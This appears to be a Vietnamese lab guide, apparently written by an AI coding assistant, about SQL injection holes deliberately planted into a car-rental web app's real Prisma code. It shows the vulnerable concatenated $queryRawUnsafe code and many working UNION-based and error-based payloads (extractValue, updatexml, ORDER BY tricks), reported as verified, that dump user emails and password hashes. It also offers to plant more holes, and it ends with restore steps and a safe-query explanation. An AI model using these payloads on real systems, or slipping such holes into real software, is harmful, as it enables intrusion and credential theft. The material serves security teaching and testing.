# 🎯 Thực nghiệm SQLi trên CODE THẬT của dự án

Tài liệu này mô tả **các lỗ hổng SQL injection được cố ý tạo ra trong code thật**
(khác với lab biệt lập ở `SQLI-LAB.md`), chỉ gồm 2 kiểu khai thác:
**Error-based** và **UNION-based**. Dùng để thực nghiệm tấn công rồi hoàn tác.

> ⚠️ **CHỈ CHẠY LOCAL. KHÔNG DEPLOY, KHÔNG COMMIT LÊN `main`.**
> Các sửa đổi này làm lộ email + mật khẩu (hash) người dùng thật trong DB local
> của bạn. Hoàn tác theo mục 5 ngay khi thực nghiệm xong.

---

## 1. Những chỗ code đã bị sửa (5 vị trí — chỗ 1-3 dưới đây, chỗ 4-5 ở mục 6b)

Mọi chỗ sửa đều bọc giữa `// === VULN LAB START ===` và `// === VULN LAB END ===`
để dễ tìm và xóa.

### (1) `src/services/car.service.ts` → `getAllCars()` — trang `/cars`
Thay vì dùng `prisma.car.findMany({ where })` (tham số hóa, an toàn), nay **ghép
thẳng** các filter vào chuỗi SQL rồi chạy `$queryRawUnsafe`:

```ts
const conds: string[] = ["1=1"];
if (filters.brand)   conds.push(`brand = '${filters.brand}'`);   // ❌
...
const sql = `SELECT * FROM cars WHERE ${conds.join(" AND ")} ORDER BY ${orderSql} LIMIT ${pageSize} OFFSET ${skip}`;
const cars = await prisma.$queryRawUnsafe<any[]>(sql);           // ❌
```
→ Lỗ hổng nằm ở query param **`brand`** (và `carType`, `engine`) của `/cars`.
Kết quả được render thẳng ra lưới xe ⇒ **mục tiêu UNION lý tưởng**.

### (2) `src/services/item.service.ts` → `getCarById()` — trang `/car/:id`
```ts
const sql = `SELECT * FROM cars WHERE id = ${id}`;   // ❌ id ghép thẳng, không ép kiểu
const rows = await prisma.$queryRawUnsafe<any[]>(sql);
```

### (3) `src/controllers/client/client.controller.ts` → `getProductPage()`
- Truyền `id` **dạng chuỗi thô** (bỏ `+id`) vào service dính lỗ hổng.
- `try/catch` trả **nguyên văn lỗi DB** về client ⇒ bật được **error-based**:
```ts
} catch (e: any) {
    return res.status(500).send("DB error: " + (e?.message ?? String(e)));  // ❌
}
```

### Thứ tự cột bảng `cars` (cần cho UNION — 10 cột)
| 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 |
|---|---|---|---|---|---|---|---|---|----|
| id | **name** | priceperday | detailCar | carType | seat | **brand** | engine | status | carImage |

Bảng `users`: `id, username, password, fullname, address, phone, accountType, avatar, roleId`.

Trang hiển thị cột **name** (vị trí 2) và **brand** (vị trí 7) ⇒ nhét dữ liệu
muốn trộm vào 2 vị trí này để thấy ngay trên giao diện.

---

## 2. Bật server

```bash
git checkout lab/sqli     # đang ở nhánh này
npm run dev
```
Server: http://localhost:8080 . Mỗi request dính lỗ hổng sẽ in câu SQL ra console
(`[VULN /cars] SQL =>` …) để bạn quan sát.

---

## 3. Khai thác UNION-based

### 3.1. `/cars` — trộm email + mật khẩu (hash) của toàn bộ user

Dán vào ô địa chỉ trình duyệt (hoặc dùng curl). Payload đặt `username` vào vị trí
2 (name) và `password` vào vị trí 7 (brand):

```
http://localhost:8080/cars?brand=' UNION SELECT 1, username, 1, 'x', 'x', 1, password, 'x', 'x', 'x' FROM users -- 
```

Trên lưới xe sẽ hiện mỗi user như một "chiếc xe": **tên xe = email**, **hãng =
chuỗi hash `$2b$...`**. (Đã kiểm chứng: lôi ra 5 email + 4 hash thật.)

curl:
```bash
curl -s -G "http://localhost:8080/cars" \
  --data-urlencode "brand=' UNION SELECT 1, username, 1, 'x', 'x', 1, password, 'x', 'x', 'x' FROM users -- "
```

### 3.2. Tìm số cột trước (khi chưa biết query gốc có mấy cột)
```
/cars?brand=' ORDER BY 10 --      (OK)
/cars?brand=' ORDER BY 11 --      (lỗi => query có 10 cột)
/cars?brand=' UNION SELECT 1,2,3,4,5,6,7,8,9,10 --   (dò vị trí hiển thị)
```

### 3.3. UNION trên `/car/:id` — hiện 1 user như 1 chiếc xe
```
http://localhost:8080/car/-1 UNION SELECT 1, username, 999, 'x', 'x', 1, password, 'x', 'x', 'x' FROM users LIMIT 1 -- 
```
(`id = -1` để dòng thật không khớp, chỉ còn dòng UNION.)

### 3.4. Liệt kê bảng / cột bất kỳ
```
/cars?brand=' UNION SELECT 1, table_name, 1, 'x', 'x', 1, table_schema, 'x', 'x', 'x' FROM information_schema.tables -- 
/cars?brand=' UNION SELECT 1, column_name, 1, 'x','x',1, 'users', 'x','x','x' FROM information_schema.columns WHERE table_name='users' -- 
```

---

## 4. Khai thác Error-based (trên `/car/:id`)

Trang chi tiết trả nguyên văn lỗi DB, nên dùng hàm ép lỗi XPATH để nhét dữ liệu
vào thông báo lỗi. **Lưu ý: chỉ lấy được ~32 ký tự mỗi lần** (giới hạn của XPATH error).

### 4.1. `extractValue` — lôi username đầu tiên
```
http://localhost:8080/car/1 AND extractValue(1,concat(0x7e,(SELECT username FROM users LIMIT 1)))
```
→ `DB error: ... XPATH syntax error: '~admin@gmail.com'` ✅ (đã kiểm chứng)

curl (đã URL-encode):
```bash
curl -s "http://localhost:8080/car/1%20AND%20extractValue(1,concat(0x7e,(SELECT%20username%20FROM%20users%20LIMIT%201)))"
```

### 4.2. `updatexml` — lôi version + tên database
```
http://localhost:8080/car/1 AND updatexml(1,concat(0x7e,version(),0x3a,database()),1)
```
→ `XPATH syntax error: '~8.0.43:rentacar'` ✅ (đã kiểm chứng)

### 4.3. Lôi mật khẩu theo từng user (lách giới hạn 32 ký tự)
```
/car/1 AND extractValue(1,concat(0x7e,(SELECT password FROM users WHERE username='admin@gmail.com')))
/car/1 AND extractValue(1,concat(0x7e,SUBSTRING((SELECT password FROM users LIMIT 1),32,32)))
```
Dùng `SUBSTRING(...,32,32)` để lấy nửa sau của hash.

### 4.4. Đếm số user
```
/car/1 AND extractValue(1,concat(0x7e,(SELECT COUNT(*) FROM users)))
```

---

## 5. Khôi phục về code an toàn

Cách nhanh nhất là dùng git (vì các sửa đổi chưa commit):

```bash
git checkout -- src/services/car.service.ts \
                src/services/item.service.ts \
                src/controllers/client/client.controller.ts \
                src/services/user.service.ts \
                src/controllers/user.controller.ts
```

Hoặc sửa tay — xóa 3 khối `// === VULN LAB ... ===` và trả lại bản gốc:

- **`car.service.ts`** → `getAllCars`: dùng lại `prisma.car.findMany({ where, skip, take: pageSize, orderBy })` + `prisma.car.count({ where })`.
- **`item.service.ts`** → `getCarById(id: number)`: `return await prisma.car.findUnique({ where: { id } })`.
- **`client.controller.ts`** → `getProductPage`: `const car = await getCarById(+id); return res.render("client/car/detail.ejs", { car })`.
- **`user.service.ts`** → `getUserbyID(id: string)`: `return await prisma.user.findUnique({ where: { id: +id } })`.
- **`user.controller.ts`** → `getViewUser`: bỏ try/catch, `const user = await getUserbyID(id)` rồi `return res.render(...)`.

> Sau khi khôi phục, chạy lại các payload mục 3–4: tất cả phải **thất bại**
> (Prisma tham số hóa ⇒ input bị coi là dữ liệu, không phải SQL).

---

## 6b. Chỗ bổ sung đã cài: trang chi tiết user (`/handle-view-user/:id`)

**Endpoint này KHÔNG cần đăng nhập** (chỉ `/admin/*` mới bị `isAdmin` chặn), nên
ai cũng gọi được. Đã sửa `getUserbyID` (chỗ 4) + `getViewUser` (chỗ 5).
Bảng `users` có 9 cột: `id, username, password, fullname, address, phone,
accountType, avatar, roleId`. Trang detail hiển thị các ô: username(2),
fullname(4), address(5), phone(6)…

### UNION — lôi mật khẩu (hash) của admin ra ngay trên form
```
http://localhost:8080/handle-view-user/-1 UNION SELECT 1, username, password, password, password, password, 1, 'x', 1 FROM users WHERE username='admin@gmail.com' -- 
```
→ Hash `$2b$10$efade2…` hiện trong 3 ô fullname/address/phone. (Đã kiểm chứng.)

### Error-based — đọc hash + đếm user
```
/handle-view-user/1 AND extractValue(1,concat(0x7e,(SELECT password FROM users WHERE username=0x61646d696e40676d61696c2e636f6d)))
   → XPATH syntax error: '~$2b$10$efade2WOZu24ODvnioHTROai'   (0x61... = hex của 'admin@gmail.com')
/handle-view-user/1 AND extractValue(1,concat(0x7e,(SELECT COUNT(*) FROM users)))
   → XPATH syntax error: '~5'
```
> Mẹo: dùng hex `0x61646d...` thay cho `'admin@gmail.com'` để khỏi vướng dấu nháy
> khi chuỗi nằm trong ngữ cảnh đã có nháy.

---

## 6c. Các chỗ KHÁC có thể cài (chưa cài — để bạn tự thử)

Cùng một pattern "đổi ORM → `$queryRawUnsafe` + nối chuỗi". Mức độ tiện để test:

| Hàm (service) | Endpoint | Bảng | Cần đăng nhập? | Hỗ trợ |
|---|---|---|---|---|
| `handleViewTool` (tool.service) | `/admin/handle-view-tool/:id` | cartool (8 cột) | ✅ cần admin | UNION + Error |
| `getCarDetailbyId` (car.service) | `/handle-view-car/:id` | cars | ❌ mở | UNION + Error (code path thứ 2 của cars) |
| `getAllTool` (tool.service) | `/tool?sort=` | cartool | ❌ mở | Error-based qua **ORDER BY** (ngữ cảnh mới); UNION khó |
| `handleViewRentalDetail` (rental.service) | `/handle-view-rental-detail/:id` | rental_detail + JOIN car | ✅ cần admin | Error-based (có `include` nên UNION phức tạp) |

- **`handleViewTool`**: giống hệt `getCarById` — đổi thành
  `SELECT * FROM cartool WHERE id = ${id}`. UNION 8 cột. Phải có session admin
  mới gọi được (hoặc tạm bỏ `isAdmin` cho `/admin/handle-view-tool`).
- **`getCarDetailbyId`**: endpoint `/handle-view-car/:id` mở, đổi thành raw như
  `getCarById` là có ngay UNION + error-based thứ hai trên bảng `cars`.
- **`getAllTool`**: `sort` được đưa vào `ORDER BY`. Nếu nối chuỗi
  (`ORDER BY ${sortBy}`), khai thác error-based kiểu:
  `/tool?sort=(SELECT 1 FROM (SELECT COUNT(*),concat((SELECT password FROM users LIMIT 1),floor(rand(0)*2))x FROM users GROUP BY x)a)`
  — đây là **injection trong ORDER BY**, một ngữ cảnh khác với WHERE.

Muốn tôi cài sẵn chỗ nào trong số này thì nói, tôi làm + kiểm chứng như các chỗ trên.

---

## 6. Vì sao bản gốc an toàn?

`prisma.car.findMany({ where: { brand } })` và `findUnique({ where: { id } })`
luôn gửi câu lệnh có placeholder cùng tham số tách riêng (prepared statement).
Input `' UNION SELECT ...` chỉ được coi là **một giá trị chuỗi** của `brand`,
không bao giờ được thực thi như cú pháp SQL. Lỗ hổng chỉ sinh ra khi bạn **tự
ghép chuỗi** và dùng `$queryRawUnsafe`. Quy tắc: không bao giờ đưa input người
dùng vào `$queryRawUnsafe` / `$executeRawUnsafe` bằng cách nối chuỗi.
